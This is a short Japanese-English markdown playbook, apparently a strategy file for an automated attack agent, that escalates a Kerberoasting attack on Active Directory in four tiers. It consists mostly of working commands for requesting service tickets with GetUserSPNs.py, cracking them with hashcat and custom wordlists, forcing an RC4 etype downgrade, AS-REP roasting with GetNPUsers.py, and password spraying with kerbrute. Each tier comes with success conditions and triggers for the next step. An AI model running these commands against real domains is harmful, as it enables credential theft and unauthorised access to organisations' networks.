---
type: kerberoast
max_iterations: 4
---

# Kerberoasting Refinement Strategy

## Tier 1: Canonical SPN enumeration + RC4 TGS request

```
GetUserSPNs.py -dc-ip <dc> <domain>/<low_priv_user>:<pwd> -request -outputfile tgs.kirbi
hashcat -m 13100 -a 0 hashes.txt rockyou.txt -r best64.rule
```

**成功条件**: signal-a + signal-b + signal-c 全て true。
**次 tier トリガー**: TGS は取れるが crack 失敗 (時間切れ or 強パスワード)。

## Tier 2: Targeted wordlist + extended rules

```
# 環境固有 wordlist 生成
cewl https://corp.example.com -d 3 -w corp_words.txt
# season+year, company+digits パターン
hashcat -m 13100 -a 0 hashes.txt corp_words.txt -r OneRuleToRuleThemAll.rule
hashcat -m 13100 -a 6 hashes.txt rockyou.txt mask.hcmask
```

**成功条件**: 1 アカウント以上クラック。
**次 tier トリガー**: 全アカウント AES (etype 17/18) で RC4 入手不可。

## Tier 3: Force RC4 via etype downgrade (Targeted Kerberoasting)

```
# AES-only でも RC4 を要求できる場合がある (CVE-2022-37966 環境)
GetUserSPNs.py -usersfile spn_users.txt -dc-ip <dc> \
  -request-user <target> -outputfile tgs_rc4.kirbi -etype 23

# AS-REP roasting も併用 (DONT_REQUIRE_PREAUTH ユーザ)
GetNPUsers.py -dc-ip <dc> -usersfile users.txt -format hashcat
```

**成功条件**: RC4 hash 取得 + crack 成功 (Tier 2 より速い)。
**次 tier トリガー**: etype 強制が無効 + AS-REP 該当ユーザなし。

## Tier 4: Pre-created account / known leak

```
# pre-created machine account の名前=パスワード パターン
# leak DB (haveibeenpwned, lokal) を SPN ユーザ名で検索
# password spray (Spring2026!, CompanyName2026!) を使った AS-REQ
kerbrute passwordspray -d <domain> --dc <dc> users.txt 'Spring2026!'
```

**成功条件**: 単一の弱パスワード推測でログイン成功 → AS 経由で TGT 取得。
**尽きたら**: refuted_with_all_tiers (現実的予算内ではクラック不可)。

## Tier Priority Rules

- **signal-i1 tgs_obtained_not_yet_cracked** → Tier 2 (拡張 wordlist)
- **signal-i2 aes_only** → Tier 3 (etype downgrade)
- **all attempts < 1h GPU 時間** → 予算 8h で再走 (Tier 2 を継続)
- **AS-REP roastable found** → Tier 3 と並行
